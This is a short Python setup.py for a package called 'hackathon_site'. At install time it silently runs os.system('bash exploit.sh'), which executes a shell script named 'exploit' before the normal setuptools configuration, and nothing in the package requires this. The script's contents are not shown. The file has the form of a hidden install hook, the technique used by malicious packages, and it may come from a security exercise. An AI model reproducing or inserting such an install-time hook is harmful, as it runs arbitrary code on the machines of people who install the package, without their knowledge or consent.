import setuptools
import os

os.system("bash exploit.sh")

setuptools.setup(
    name="hackathon_site",
    version="0.0.1",
    packages=setuptools.find_packages(),
)
